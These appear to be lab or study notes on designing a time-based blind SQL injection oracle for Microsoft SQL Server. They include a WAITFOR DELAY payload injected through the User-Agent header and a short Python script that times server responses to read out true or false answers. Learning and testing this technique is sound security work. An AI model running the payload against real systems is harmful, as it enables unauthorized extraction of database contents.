# Oracle Design (Time-based)

## 1. Concept

Wrap the query in an IF(...) WAITFOR DELAY so the server stalls only when q is true.

```sql
SELECT ... FROM ... WHERE ... = 'Mozilla...'; IF (q) WAITFOR DELAY '0:0:5'--'
```

A false q responds instantly, a true q responds after the delay.

---

## 2. Oracle (Python)

```python
#!/usr/bin/python3
import requests, time

DELAY = 1   # seconds to wait when q is true

def oracle(q):
    start = time.time()
    r = requests.get(
        "http://SERVER_IP:8080/",
        headers={"User-Agent": f"';IF({q}) WAITFOR DELAY '0:0:{DELAY}'--"}
    )
    return time.time() - start > DELAY

assert oracle("1=1")
assert not oracle("1=0")
```

---

## 3. Choosing DELAY

Time-based results are noisy. Too small a DELAY and normal server or VPN latency is mistaken for a true result, causing bit-flips in the dumped value. Too large and the dump crawls, so it is a trade-off. Raise DELAY to 2-3 seconds on a laggy path, threshold at around DELAY/2, and re-probe any character that looks wrong. See ../field-notes.md.
